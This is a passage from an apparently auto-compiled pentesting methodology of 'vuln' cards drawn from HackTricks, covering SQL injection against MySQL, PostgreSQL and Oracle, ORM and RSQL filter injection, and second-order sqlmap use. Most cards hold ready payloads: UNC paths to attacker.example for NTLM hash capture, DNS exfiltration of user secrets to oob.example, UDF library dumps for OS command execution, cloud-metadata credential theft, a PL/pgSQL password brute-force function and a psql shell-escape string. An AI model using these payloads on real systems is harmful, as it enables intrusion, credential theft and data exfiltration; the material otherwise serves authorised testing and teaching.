- MySQL/MariaDB/Percona backend reachable via SQLi
- FILE privilege granted to the DB account (SHOW GRANTS)
- secure_file_priv empty ("") or set to a directory that permits the target path (NULL disables)
- Windows database host (for SMB/UNC primitives)
- nonempty @@plugin_dir writable by mysqld (for UDF RCE)
- INSERT on mysql system schema (needed to register loadable functions)


## Detection
- SELECT @@global.secure_file_priv; SELECT @@plugin_dir; SHOW GRANTS;
- SELECT LOAD_FILE('C:\\Windows\\win.ini') to confirm file read
- Point LOAD_FILE at an attacker UNC share and watch for inbound SMB auth (port 445) / DNS resolution
- A DNS hit proves name resolution, not successful SMB access


## Exploitation
- LOAD_FILE('\\\\attacker.example\\share\\file') forces the Windows host to attempt SMB auth to attacker (credential/NetNTLM leak)
- Blind OOB: encode selected data into the server component of a UNC path so Windows resolves it via DNS, carrying output even when SQL response is NULL
- Hex-encode fixed-size byte chunks (24 bytes) as DNS labels, use a random request tag + chunk id (p01/p25/p49...), hex-decode observed labels in order
- Stacked LOAD DATA INFILE / LOAD XML INFILE (non-LOCAL) make the server open a literal UNC path for reachability/SMB checks
- UDF RCE: SELECT 0x<hexlib> INTO DUMPFILE '<plugin_dir>/lib.so', then CREATE FUNCTION ... SONAME to register and invoke native code (e.g. lib_mysqludf_sys for OS command exec)


## Escalation
- Outbound SMB auth => NetNTLM challenge-response capture => offline crack / relay
- LOAD_FILE arbitrary server-side file read (within secure_file_priv)
- UDF chain => native code / OS command execution as the mysqld account


## Bypasses
- Encode exfil data into UNC hostname so DNS carries output past a NULL-only SQL response
- Change random DNS tag on every retry to defeat client and recursive resolver caching


## Payloads
```
SELECT LOAD_FILE('\\\\attacker.example\\share\\file')
SELECT LOAD_FILE(CONCAT('\\\\','r7f3-p01-',LOWER(HEX(SUBSTRING(CAST(IFNULL((SELECT secret FROM app.users LIMIT 1),'') AS BINARY),1,24))),'.oob.example','\\share\\x'))
LOAD DATA INFILE '\\\\attacker.example\\share\\probe.txt' INTO TABLE app.import_probe
SELECT 0x<hex-encoded-library> INTO DUMPFILE '<plugin_dir>/library_name.so'
```


## Tools
- sqlmap --dns-domain oob.example (blind DNS exfil)
- sqlmap --udf-inject --shared-lib
- lib_mysqludf_sys
- Responder / SMB listener for credential capture


## Notes
- Better described as an outbound SMB/credential-leak primitive than general SSRF: destination port (445) is not freely selectable and it is not arbitrary HTTP
- Do NOT add LOCAL to LOAD DATA/XML; LOCAL makes the MySQL client read the file (different, client-side primitive)
- UDF RCE requires ALL: writable lib + write reaching @@plugin_dir + register privilege + OS permits mysqld to load it
- plugin_dir enforcement introduced in MySQL 5.0.67; older/empty-var releases search dynamic-linker directories


## Related
- pentesting-web/sql-injection/README.md#out-of-band-exploitation
- network-services-pentesting/pentesting-mysql.md#mysql-file-rce
- pentesting-web/sql-injection/postgresql-injection (NTLM challenge disclosure parallel)

---

<!-- card:network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md -->
### ▸ PostgreSQL dblink Privesc, Port Scan & NTLM Leak
*source: `methodology/cards/vuln/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md`*

# PostgreSQL dblink Privesc, Port Scan & NTLM Leak

`pentesting-web/sql-injection/postgresql-injection/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md)

> From a PostgreSQL injection/foothold, load the dblink extension to escalate via trust-misconfigured pg_hba.conf loopback connections, use dblink_connect errors as a port-scan oracle, and force the Windows service account into SMB auth against an attacker UNC path to leak NTLM hashes.

## Fire when you see (fingerprints)
- PostgreSQL backend (>=9.1 for CREATE EXTENSION dblink), SQL injection or direct DB role access
- pg_hba.conf lines: 'local all all trust' or 'host all all 127.0.0.1/32 trust'
- Windows-hosted PostgreSQL (for COPY FROM UNC / NTLM leak)
- DB role permitted to CREATE EXTENSION / run server-side COPY


## Detection
- CREATE EXTENSION dblink; (needs required role privilege, PG >=9.1)
- Confirm active HBA path with SHOW hba_file; common Debian/Ubuntu path /etc/postgresql/<major>/main/pg_hba.conf
- dblink_connect error differences form a crude port oracle (distinct messages for closed vs filtered/timeout vs HTTP vs HTTPS targets)
- dblink_connect_u() execution is revoked from PUBLIC by default (lets non-superusers use auth methods exposing server creds) — usable only if a privileged admin granted it


## Exploitation
- Privesc via trust HBA + dblink: SELECT * FROM dblink('host=127.0.0.1 user=postgres dbname=postgres','SELECT ...') RETURNS (result TEXT) — connect as postgres over trusted loopback to read data you shouldn't access (e.g. pg_shadow usename/passwd)
- Port scan: SELECT * FROM dblink_connect('host=<ip> port=<port> ... connect_timeout=10') and read error DETAIL to distinguish open/closed/filtered and HTTP vs HTTPS services
- NTLM leak (Windows): COPY test FROM E'\\\\attacker-machine\\footestbar.txt' makes the service account attempt SMB auth to the attacker UNC path -> capture with Responder


## Escalation
- Loopback-trust dblink -> dump pg_shadow password hashes -> crack/reuse for DB superuser
- Port oracle -> map internal network reachable from the DB host (SSRF-like internal recon)
- COPY-to-UNC NTLM capture -> relay/crack NetNTLM for lateral movement / privilege escalation


## Bypasses
- dblink loopback connection reuses established trust to reach 'any user' access permitted by 'host all all 127.0.0.1/32 trust'
- PL/pgSQL SECURITY DEFINER function builds dynamic COPY to exfiltrate current user to an external Burp Collaborator host, working around static-path limits


## Payloads
```
CREATE EXTENSION dblink;
SELECT * FROM dblink('host=127.0.0.1 user=postgres dbname=postgres','select usename, passwd from pg_shadow') RETURNS (result1 TEXT, result2 TEXT);
SELECT * FROM dblink_connect('host=216.58.212.238 port=443 user=name password=secret dbname=abc connect_timeout=10');
COPY test FROM E'\\\\attacker-machine\\footestbar.txt';
SECURITY DEFINER plpgsql: build COPY test(retval) FROM E'\\\\'||userval||'.xxxx.burpcollaborator.net\\test.txt' to exfil current user OOB
```


## Tools
- Responder (or equivalent SMB listener) for NTLM capture
- Burp Collaborator (OOB exfil via crafted COPY FROM UNC hostname)


## Notes
- pg_hba.conf is readable only by postgres user/group and writable only by postgres user; local-trust is commonly left during password recovery so it is sometimes found in the wild
- Local-trust privesc is useful mainly when you already have a shell on the victim to reach the DB socket
- NTLM/UNC leak requires a role allowed to run the server-side COPY and outbound SMB reachability
- dblink_connect_u() can expose server credentials via permitted auth methods — hence PUBLIC revocation by default


## Related
- pentesting-web/sql-injection/postgresql-injection/ (PostgreSQL injection techniques)

---

<!-- card:oracle-injection.md -->
### ▸ Oracle SQL Injection to SSRF/XSPA and OOB Exfiltration
*source: `methodology/cards/vuln/oracle-injection.md`*

# Oracle SQL Injection to SSRF/XSPA and OOB Exfiltration

`pentesting-web/sql-injection/oracle-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/oracle-injection.md)

> Oracle PL/SQL network packages (UTL_HTTP, UTL_TCP, UTL_SMTP, DBMS_LDAP, UTL_INADDR, DBMS_CLOUD) let a SQL-injection point make outbound HTTP/TCP/DNS requests for SSRF, port scanning, cloud-metadata theft and blind data exfiltration.

## Fire when you see (fingerprints)
- Oracle DB backend (ORA-##### error codes in responses, e.g. ORA-31203, ORA-29276, ORA-29263, ORA-24247, ORA-29257)
- SQL injection sink against an Oracle data source
- v$version / v$instance / dual references work; PL/SQL error text


## Detection
- Confirm Oracle via error strings and dual/v$ queries
- Enumerate effective network ACL surface the account can reach: SELECT host,lower_port,upper_port,privilege,status FROM user_host_aces
- Reproduce host-precedence with DBMS_NETWORK_ACL_UTILITY.CONTAINS_HOST(target, host)
- Calibrate OOB/port-state against known-open and known-closed controls; enable UTL_HTTP.SET_DETAILED_EXCP_SUPPORT(TRUE) before treating an error as a port state
- Distinguish failure signals: ORA-24247 = ACL denied, ORA-29257 = DNS name not resolved, ORA-29024 = TCP/TLS reached but cert validation failed, ORA-29273 = generic UTL_HTTP failure, ORA-29263 = HTTP protocol error (connection reached non-HTTP/HTTP service)


## Exploitation
- UTL_HTTP.request('http://169.254.169.254/latest/meta-data/...') - most common OOB/SSRF primitive, also rudimentary port scan via http://host:port
- HTTPURITYPE('http://...').getclob() - alternate HTTP GET fetch
- DBMS_LDAP.INIT(host,port) - DNS exfil + port scanner (returns session value on connect, ORA-31203 on failure)
- UTL_SMTP.OPEN_CONNECTION(host,port,timeout) - TCP reachability (ORA-29276 timeout, ORA-29278 with SMTP 421 = peer answered)
- UTL_TCP.open_connection + write_line/get_line - raw TCP, craft arbitrary method+headers to query cloud metadata of any provider
- UTL_INADDR.GET_HOST_ADDRESS(label) - forces DNS resolution for blind exfil (NOT an ACL bypass on supported releases)
- Stateful UTL_HTTP BEGIN_REQUEST + SET_HEADER - reach authenticated internal APIs/metadata needing custom headers (e.g. Metadata-Flavor: Google)
- DBMS_CLOUD.SEND_REQUEST (Autonomous DB / cloud-enabled) - GET/PUT/POST/HEAD/DELETE with JSON headers+body, credential_name=>NULL for anonymous endpoints


## Escalation
- SSRF -> cloud instance metadata service (169.254.169.254) -> IAM/security-credentials theft
- Blind SQLi -> OOB DNS/HTTP channel for data exfiltration (hex-encode + chunk + index for reordering)
- Outbound TCP control -> internal port scanning / service interaction from DB server
- UTL_HTTP wallet_path => 'system:' may enable HTTPS callouts without a hand-built wallet on newer releases


## Bypasses
- Encode exfil value as DNS-safe hex label: LOWER(RAWTOHEX(UTL_RAW.CAST_TO_RAW(SUBSTR(...,1,20)))) || '.01.oob.example'
- Callback can still be observed even when the SQL expression ultimately raises an error
- Application-owned PL/SQL wrappers may expose network calls when direct package EXECUTE is revoked (inspect grants, validation, effective principal, call path)


## Payloads
```
select UTL_HTTP.request('http://169.254.169.254/latest/meta-data/iam/security-credentials/adminrole') from dual
SELECT HTTPURITYPE('http://169.254.169.254/latest/meta-data/instance-id').getclob() FROM dual
SELECT DBMS_LDAP.INIT((SELECT version FROM v$instance)||'.'||(SELECT user FROM dual)||'.<uniq>.burpcollaborator.net',80) FROM dual
UTL_HTTP.BEGIN_REQUEST('http://169.254.169.254/computeMetadata/v1/instance/id','GET'); UTL_HTTP.SET_HEADER(req,'Metadata-Flavor','Google')
SELECT UTL_HTTP.REQUEST('https://oob.example/ping', wallet_path => 'system:') FROM dual
DBMS_CLOUD.SEND_REQUEST(credential_name=>NULL, uri=>'https://oob.example/db', method=>DBMS_CLOUD.METHOD_GET, headers=>JSON_OBJECT(...))
SELECT UTL_INADDR.GET_HOST_ADDRESS(LOWER(RAWTOHEX(UTL_RAW.CAST_TO_RAW(SUBSTR((SELECT banner FROM v$version WHERE ROWNUM=1),1,20))))||'.01.oob.example') FROM dual
```


## Tools
- ODAT (quentinhardy/odat) - utlhttp, httpuritype, utltcp modules; test-module and --scan-ports (requires Oracle creds, no dbms_cloud module)
- docker-oracle-12c (MaksymBilenko) for lab setup
- Burp Collaborator / OAST


## Notes
- Since Oracle 11g fine-grained network ACLs cover UTL_TCP/SMTP/MAIL/HTTP/INADDR, DBMS_LDAP, HttpUriType; EXECUTE grant and reach permission are separate conditions
- Never label a port open/closed from one Oracle error; compare repeatable timing + detailed exceptions against controls
- DBMS_CLOUD timeout arg controls async work-request polling, not synchronous TCP connect/read timeout
- ODAT does not auto-convert a web SQLi point into an OOB payload
- Defenses: bind variables, revoke EXECUTE on network packages, restrict ACLs to exact host/port, block DB egress to link-local metadata


## Related
- SQL injection to SSRF/XSPA (ibreak.software)
- mssql-injection.md

---

<!-- card:orm-injection.md -->
### ▸ ORM Injection / ORM Leak Oracles
*source: `methodology/cards/vuln/orm-injection.md`*

# ORM Injection / ORM Leak Oracles

`pentesting-web/orm-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/orm-injection.md)

> Passing attacker-controlled keys/objects into ORM filter/where/find APIs (Django, Beego, Prisma, Strapi, Entity Framework/OData, Dynamic LINQ, Ransack) lets an attacker traverse relations and use operator predicates to leak secrets (passwords, reset tokens, TFA seeds) as a boolean/timing oracle, bypass filters, forge auth, and even reach RCE.

## Fire when you see (fingerprints)
- Handlers spreading request data into filters: Article.objects.filter(**request.data) (Django), prisma.article.findMany(req.body.filter) / where: req.query.filter (Prisma), Post.ransack(params[:q]) (Ruby)
- field__operator DSL in URLs: ?filter=created_by__user__password__icontains=pbkdf (Django/Beego); q=password=~$argon2id$ (Harbor)
- Strapi Content API with undocumented where key: ?where[updatedBy][resetPasswordToken][$startsWith]=d
- OData/EF: /odata/...?$filter=CreatedBy/TfaSecret ge 'M' ; result counts or pagination metadata reflecting matches
- Dynamic LINQ error 'Methods on type 'Assembly' are not accessible' on a sort/filter param
- Responses exposing an oracle: row presence, count, meta.pagination.total, response length, or timing; auth tables reachable via relations (updatedBy/createdBy/owner/user/admin)


## Detection
- Send a relational/operator key and watch for differential responses (matched vs not) — presence/count/length/timing
- Safe differential: baseline GET /api/<collection> vs GET /api/<collection>?where[id][$lt]=-1 — on vulnerable Strapi both 200 but total changes to 0; patched strips the key so total unchanged
- Dynamic LINQ: send invalid expression to detect parser, then the blocked/allowed reflection pair; 'Assembly not accessible' error confirms sink
- Harbor/Beego: probe GET /api/v2.0/users?q=password=~$argon2id$ and watch returned rows
- Account for DB collation: default MySQL/MariaDB/SQLite/MSSQL often case-insensitive — use regex/GLOB/BINARY for case-sensitive secrets


## Exploitation
- Django: lookup expressions to brute secrets char by char — {"username":"admin","password_startswith":"a"}; relational traversal created_by__user__password__contains; group/permission M2M pivots created_by__user__groups__user__password
- Filter bypass: traverse a relation back to the guarded table so is_secret=False applies to a joined row while attacker relation selects secret data (categories__articles__id=2)
- ReDoS error/time oracle when responses are identical: password__regex with catastrophic backtracking (PostgreSQL has no regex timeout protection differences; MariaDB no timeout)
- Beego/Harbor: parseExprs overwrites non-relation segment so email__password__startswith=foo passes Filterable(email) but executes password__startswith; fuzzy builder appends __icontains after validation
- Prisma: include/select to pull related user password; where operator injection {startsWith}/{not}/{contains}; type confusion {"resetToken":{"not":"E"}} matches any user -> auth bypass; many-to-many loopback to leak unpublished/other data; OR/NOT + 1000-string CONTAINS_LIST for timing
- Strapi: smuggle undocumented where tree -> boolean oracle on resetPasswordToken/email, chain leaked token with /admin/forgot-password + /admin/reset-password for admin ATO + JWT
- EF/OData: TextFilter reflection helper wraps every string property in .Contains(term) (Directus CVE-2025-64748 leaked token/tfa_secret); $filter ge/lt comparison binary-search per char
- Dynamic LINQ (System.Linq.Dynamic.Core) CVE-2023-32571: reach any method via MethodInfo.Invoke (returns Object) -> OS command exec / load arbitrary assembly -> RCE
- Ransack: q[user_reset_password_token_start]=0..9 brute-force reset token


## Escalation
- Boolean/timing oracle -> full secret exfiltration (password hashes, salts, reset tokens, TOTP seeds) one char at a time
- Leaked reset/magic-link token -> account/admin takeover via normal reset flow -> admin JWT
- Dynamic LINQ reflection -> RCE and arbitrary assembly loading


## Bypasses
- Harbor filter:"false" deny-list bypassed because only first __ segment validated while parseExprs overwrites later segment
- Strapi validators inspect only known keys and silently keep unknown ones; query transformer merges via ...rest spread into ORM sink
- OData: even when contains() disabled, ge/lt comparison on exposed EDM properties still leaks
- Dynamic LINQ accessible-type allowlist bypassed because 2016 change allowed any public method returning an accessible type, and Invoke returns Object


## Payloads
```
{"created_by__user__password__contains":"pass"}
created_by__user__groups__user__password
{"created_by__user__password__regex":"^(?=^pbkdf2).*.*.*.*.*.*.*.*!!!!$"} (ReDoS oracle)
/search?filter=created_by__user__password__icontains=pbkdf (Beego)
email__password__startswith=foo (Harbor parseExprs overwrite)
{"resetToken":{"not":"E"},"password":"newpass"} ; resetToken[not]=E ; /reset?resetToken[contains]=argon2
GET /api/articles?where[updatedBy][resetPasswordToken][$startsWith]=d
GET /odata/Articles?$filter=CreatedBy/TfaSecret ge 'M'&$top=1
GET /posts?q[user_reset_password_token_start]=0 (Ransack)
```


## Tools
-  sqlmap-style custom brute scripts
- Z3 (not here)
- Joi/Ajv/Zod (defense)
- sanitizeFilter / Ransack allow-list (defense)


## Notes
- Treat any middleware translating user strings into ORM operators (Prisma/Sequelize wrappers, EF dynamic LINQ, Beego Filter, Ransack) as high-risk sinks unless strict field+operator allow-lists exist
- Collation calibration (punctuation/digit ordering, case sensitivity) dramatically speeds binary-search leaks
- Affected real CVEs: Strapi CVE-2026-27886/GHSA-rjg2-95x7-8qmx (fixed 5.37.0), Directus CVE-2025-64748, Dynamic LINQ CVE-2023-32571 (fixed 1.3.0), Harbor patch bypass v2.13.1


## Related
- nosql-injection.md
- server-side-javascript-injection.md
- 9200-pentesting-elasticsearch.md
- sql-injection

---

<!-- card:pl-pgsql-password-bruteforce.md -->
### ▸ PL/pgSQL Password Bruteforce
*source: `methodology/cards/vuln/pl-pgsql-password-bruteforce.md`*

# PL/pgSQL Password Bruteforce

`pentesting-web/sql-injection/postgresql-injection/pl-pgsql-password-bruteforce.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/pl-pgsql-password-bruteforce.md)

> With PL/pgSQL and the dblink extension available, an attacker creates a server-side function that brute-forces PostgreSQL credentials from inside the database using self-connections.

## Fire when you see (fingerprints)
- PostgreSQL back end reachable via SQL injection or direct query access
- pg_language row for 'plpgsql' present (installed by default)
- PUBLIC holds USAGE on plpgsql language AND user has CREATE on target schema
- dblink extension present (or CREATE EXTENSION dblink permitted)


## Detection
- SELECT lanname,lanacl FROM pg_language WHERE lanname='plpgsql' (empty lanacl = PUBLIC can use)
- Verify CREATE privilege on the schema (PG15+ no longer grants CREATE on public by default)
- Confirm dblink function exists or can be created with CREATE EXTENSION dblink


## Exploitation
- Create a PL/pgSQL function that loops candidate passwords and calls dblink() to attempt a login, catching sqlclient_unable_to_establish_sqlconnection to detect failures and RETURN on success
- 4-char charset brute (chr(a)||chr(b)||... over 65..122)
- Dictionary attack: pull a wordlist over dblink from a remote postgres and try each entry


## Escalation
- Recovered credentials -> authenticate as higher-privileged DB user / lateral DB access via dblink to other hosts


## Payloads
```
CREATE OR REPLACE FUNCTION brute_force(host TEXT,port TEXT,username TEXT,dbname TEXT) RETURNS TEXT AS $$ ... FOR a IN 65..122 LOOP ... PERFORM(SELECT * FROM dblink('host='||host||' port='||port||' dbname='||dbname||' user='||username||' password='||word,'SELECT 1') RETURNS (i INT)); RETURN word; EXCEPTION WHEN sqlclient_unable_to_establish_sqlconnection THEN END; ... $$ LANGUAGE 'plpgsql';
select brute_force('127.0.0.1','5432','postgres','postgres');
dictionary variant: FOR word IN (SELECT word FROM dblink('host=1.2.3.4 user=name password=qwerty dbname=wordlists','SELECT word FROM wordlist') RETURNS (word TEXT)) LOOP ...
```


## Tools
- dblink (PostgreSQL extension)


## Notes
- Target user must exist on the DB for the brute to confirm
- Even 4-char brute may take several minutes
- REVOKE ALL PRIVILEGES ON LANGUAGE plpgsql FROM PUBLIC changes lanacl to {admin=U/admin}, signalling locked-down language


## Related
- sql-injection
- postgresql-injection

---

<!-- card:postgresql-injection.md -->
### ▸ PostgreSQL Injection: dblink/COPY Network Abuse, WAF Bypass, and psql Escaping Break (CVE-2025-1094)
*source: `methodology/cards/vuln/postgresql-injection.md`*

# PostgreSQL Injection: dblink/COPY Network Abuse, WAF Bypass, and psql Escaping Break (CVE-2025-1094)

`pentesting-web/sql-injection/postgresql-injection/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/postgresql-injection/README.md)

> PostgreSQL SQLi exploitation toolkit: dblink/lo_import OOB exfiltration and network interaction, XML/hex/CHR/dollar-quote WAF-bypass building blocks, stacked time-based side effects, and an invalid-multibyte-lead-byte trick that breaks libpq escaping feeding psql scripts to reach \! shell command execution.

## Fire when you see (fingerprints)
- PostgreSQL backend confirmed via SQLi (error strings, pg_sleep timing)
- dblink extension available (dblink_connect, lo_import)
- backend that escapes input with PQescapeString/PQescapeStringConn/PQescapeLiteral/PQescapeIdentifier then pipes a SQL script to the psql client (appliances/admin tools)
- error 'invalid byte sequence for encoding "UTF8": 0xc0 0x27'
- client_encoding BIG5 with server encoding EUC_TW or MULE_INTERNAL


## Detection
- Stacked time test: id=1; select pg_sleep(10);-- -
- Superuser oracle: 1; SELECT case when (SELECT current_setting('is_superuser'))='on' then pg_sleep(10) end;-- -
- Confirm psql-escaping break by comparing a normal value, a value with a raw 0xC0 byte, and 0xC0 followed by a single quote; error or behaviour change only in the last case indicates broken escaping


## Exploitation
- lo_import loads a server-side file as a large object (OID); embed the OID in a dblink_connect connection string to an attacker PostgreSQL endpoint for OOB exfiltration of large-object contents in the username
- dblink + COPY FROM for privilege escalation, port scanning, NTLM challenge-response capture, and exfiltration
- query_to_xml / database_to_xml collapse many rows / whole DB into one XML value/row
- psql break: a lead byte like 0xC0 claims 2 bytes so a following ' (0x27) is copied un-doubled; psql rejects the invalid sequence, the raw ' closes the literal, and \! meta-command runs an OS shell command


## Escalation
- dblink network interaction => privilege escalation / internal port scan / NTLM capture
- CVE-2025-1094 (and CVE-2024-12356 BeyondTrust) => OS command execution via psql \! meta-command
- database_to_xml => full database dump in a single row


## Bypasses
- String functions as WAF-bypass building blocks
- Hex via convert_from('\x...','UTF8') to pass whole queries as hex and bypass filters
- CHR(65)||CHR(87)... character concatenation when quotes are forbidden (basic SELECT/INSERT/DELETE only)
- Dollar-quoting: $$hacktricks$$ or $TAG$hacktricks$TAG$ instead of single quotes
- Invalid UTF-8 multibyte lead byte (0xC0/0xE0 + quote) defeats libpq escaping fed to psql


## Payloads
```
id=1; select pg_sleep(10);-- -
SELECT query_to_xml('select * from pg_user',true,true,'')
SELECT database_to_xml(true,true,'')
SELECT CHR(65)||CHR(87)||CHR(65)||CHR(69)
SELECT $$hacktricks$$;  SELECT $TAG$hacktricks$TAG$;
;select query_to_xml(convert_from('\x73656c...','UTF8'),true,true,'')-- -h
hax\xC0'; \! id #
```


## Tools
- sqlmap
- PayloadsAllTheThings PostgreSQL Injection cheatsheet
- psql meta-commands (\!)


## Notes
- Whether a sink accepts stacked queries depends on its client library/execution API; even without a second clean result, pg_sleep side effect may still be observable
- query_to_xml/database_to_xml can DoS the server or your own client on large data
- CHR concatenation does not work for all SQL statements
- CVE-2025-1094 fixed in PostgreSQL 17.3, 16.7, 15.11, 14.16, 13.19
- Same bug class as the GBK quote bypass but in the client tool parsing escaped output


## Related
- network-privesc-port-scanner-and-ntlm-chanllenge-response-disclosure.md
- network-services-pentesting/pentesting-postgresql.md
- pentesting-web/sql-injection/README.md#gbk-authentication-bypass
- CVE-2025-1094
- CVE-2024-12356

---

<!-- card:rsql-injection.md -->
### ▸ RSQL Injection
*source: `methodology/cards/vuln/rsql-injection.md`*

# RSQL Injection

`pentesting-web/rsql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/rsql-injection.md)

> When a REST/JSON:API exposes attacker-controlled RSQL/FIQL filter expressions without restricting permitted fields, relations and operators, an attacker reads unauthorized data, enumerates users, bypasses authorization, achieves IDOR/impersonation, and (on analytics/mutation endpoints) can strip auth WHERE clauses or reach SQLi.

## Fire when you see (fingerprints)
- Query params shaped like filter=field==value, ?q=columnA==valueA, filter[TYPE]=field==value
- Accept/Content-Type: application/vnd.api+json (JSON:API / Elide backends)
- RSQL/FIQL operators in traffic or docs: == != =q= =like= =in= =out= =notlike= =lt= =le= =gt= =ge= =rng= and ; , logical joins
- Parser error strings like 'Unknown operator' / 'Unknown property' on malformed operators
- Non-standard operators =ilike= =all= =notAssigned= =ini= =isnull= =isempty= =between= =hasmember= (Elide/custom JPA translators)
- Params include=, sort=, page[size], page[number], fields[resource], search=
- Friendly field aliases in UI/docs (e.g. compCode, compId) that map to dotted paths (company.code)
- Registration/existence endpoints that accept email and return true/false
- Swagger/OpenAPI /doc exposing per-attribute filter params
- Java stack: rsql-parser, rsql-jpa-specification, Elide, MOLGENIS


## Detection
- Send harmless probes: ?filter=id==test, ?q==test, malformed =foo= and watch for verbose parser errors leaking operator/property names
- Fingerprint reserved grammar chars " ' ( ) ; , = ! ~ < > : values containing them only work when quoted (name=='a,b')
- Probe operator support to fingerprint the translator layer not just parser: ==*foo*, =ini=*foo*, =isnull=true, =isempty=true, =between=(1,10), =hasmember=
- Pull /doc, /swagger, OpenAPI to recover valid selectors without brute-forcing field names
- Test both type-specific filter[user]=role==admin and global filter=authors.name=='x';title=='y' traversing relationships
- Compare response sizes flipping ; (AND) vs , (OR) as a boolean oracle


## Exploitation
- Information leakage / user enumeration: GET /api/registrations?filter[userAccounts]=email=='victim@domain' returns full user object (email, sub, status, tenants) instead of a boolean
- Authorization evasion: when /api/users returns 403 for low-priv role, GET /api/users?filter[users]=id=in=(*a*) returns the full user list (emails, phones, tax IDs)
- Privilege escalation: enumerate admin via ?include=role&filter[companyUsers]=user.id=='<id>', recover admin userRoleId/key, then replace filter with admin's id on /api/functionalities/allPermissionsFunctionalities to inherit admin permissions
- IDOR / impersonation: GET /api/users?include=language,country&filter[users]=id=='<otherUserId>' returns another user's profile; include= may also expose related/sensitive fields (password, language, country)
- Boolean/wildcard exfil: filter[users]=email==*%@example.com;status==ACTIVE, OR-flip with , to compare sizes
- Range/proximity enumeration: filter[users]=createdAt=rng=(2024-01-01,2025-01-01) enumerates by year without exact IDs


## Escalation
- Read-only filter injection -> full dataset enumeration -> authz bypass -> privilege escalation by injecting a known admin identifier
- Pivot into SQLi: on Elide analytics endpoints with field arguments/parameterized columns a TEXT param containing -- strips the generated authorization WHERE clause (CVE-2022-24827)
- PostgreSQL jsonb traversal (data.user.id==1) and stored-procedure syntax @upper[code]==HELLO (rsql-jpa-specification) reach nested JSON / function-backed selectors
- Data modification/deletion only when a mutation endpoint applies the injected filter to select records for update/delete


## Bypasses
- Many implementations double-parse URL params: double-encode ( ) * ; (e.g. %2528admin%2529) to bypass naive blocklists/WAFs
- Fuzz both friendly alias and canonical dotted path (compId vs company.id) to hit allow-list gaps / hidden joins
- Test same predicate on root collection and related collection — authorization bugs often exist on only one path
- For =like= operators test %, _ and the configurable escape char (predicates often forget to escape wildcards consistently across MySQL/PostgreSQL/SQL Server)


## Payloads
```
/products?filter=price>100;category==electronics
/api/registrations?filter[userAccounts]=email=='victim@domain.local'
/api/users?filter[users]=id=in=(*a*)
/api/companyUsers?include=role&filter[companyUsers]=user.id=='<adminId>'
/api/functionalities/allPermissionsFunctionalities?filter[companyUsers]=user.id=='<adminId>'
/api/users?include=language,country&filter[users]=id=='<otherUserId>'
filter[users]=email==*%@example.com;status==ACTIVE
filter[users]=createdAt=rng=(2024-01-01,2025-01-01)
%2528admin%2529 (double-encoded parens WAF bypass)
author.books.price.total / data.roles.id==1 / @upper[code]==HELLO
```


## Tools
- rsql-parser CLI (Java): java -jar rsql-parser.jar "name=='*admin*';status==ACTIVE" (validates payload, prints AST)
- pyrsql (Python builder): RSQL().and_('email==*admin*','status==ACTIVE').or_('role=in=(owner,admin)')
- ffuf / turbo-intruder iterating wildcard positions *a*, *e* inside =in= lists to enumerate IDs/emails


## Notes
- RSQL = FIQL-based URI-compliant filter language for REST; normally builds read filters not raw SQL, so default impact is unauthorized read/enumeration/authz-bypass, not direct RCE
- Operator set: ; /and, , /or, ==, =q= (search/contains), =like=, =in=(a,b), =out=(a,b), !=, =notlike=, < /=lt=, <= /=le=, > /=gt=, >= /=ge=, =rng=(from,to)
- Translation layer (rsql-jpa-specification, Elide, custom JPA) is where unsafe string concatenation and the real SQLi surface live — focus review on non-standard operators
- Elide 5+ FIQL default is case-sensitive; compare name==admin vs name=ini=*ADMIN* to fingerprint


## Related
- pentesting-web/sql-injection/README.md
- pentesting-web/ldap-injection.md
- CVE-2022-24827 (Elide GHSA-8xpj-9j9g-fc9r)

---

<!-- card:second-order-injection-sqlmap.md -->
### ▸ Second-Order SQL Injection with sqlmap
*source: `methodology/cards/vuln/second-order-injection-sqlmap.md`*

# Second-Order SQL Injection with sqlmap

`pentesting-web/sql-injection/sqlmap/second-order-injection-sqlmap.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/sql-injection/sqlmap/second-order-injection-sqlmap.md)

> Automate second-order SQLi where the payload is stored in one request and executed when a later request reads/renders it, driving the full store-retrieve-execute flow with sqlmap.

## Fire when you see (fingerprints)
- Input stored in one endpoint but rendered/consumed by a different view/export/moderation/admin endpoint
- Registration/profile fields later shown in admin panels
- Filenames or image metadata queried later
- Sorting/filtering preferences saved server-side and replayed
- Workflow state executed only after a preview/export/moderation action
- Stored value with unmatched quote ' causes SQL error, HTML truncation, or 500 on a later consumer page
- Storage POST returns 302 redirect whose Location is the newly created record that immediately evaluates the stored value


## Detection
- Store a record containing an unmatched delimiter such as ' then visit every view/export/moderation/details endpoint that later consumes it
- Vulnerable query is in the second step if the stored value causes SQL error, HTML truncation where the record renders, or other failure on the consumer
- Confirm through the full store -> retrieve -> execute flow for every payload attempt
- For reflected UNION sink, increment selected marker count until the delayed page renders again, then replace markers with version()/user() to locate reflected columns


## Exploitation
- sqlmap -r store.txt -p param --second-url to point at the GET URL that executes/reads the injection
- sqlmap --second-req file.txt to supply a full custom trigger request from a file
- When storage POST redirects to the sink: use --technique U, follow the redirect, answer NO to resending the POST body so sqlmap requests the generated Location as a GET consumer
- tamper script that performs auxiliary actions (register payload as email, logout, login) and returns the payload unchanged - runs once per payload attempt
- --preprocess hook to modify the full HTTP request before send (add nonce/param/header normalization)
- --postprocess hook to strip dynamic HTML so sqlmap diffs only the stable fragment


## Escalation
- Full data extraction with -a only when engagement scope permits
- Chain complex flows: create account with SQLi in email -> logout -> login -> trigger execution request


## Bypasses
- --csrf-token / --csrf-url / --csrf-method when store or trigger needs a fresh anti-CSRF token per attempt
- --live-cookies cookies.txt to reload session cookies refreshed by a background browser/Burp macro
- --safe-req + --safe-freq to keep session alive when app logs you out after failed probes
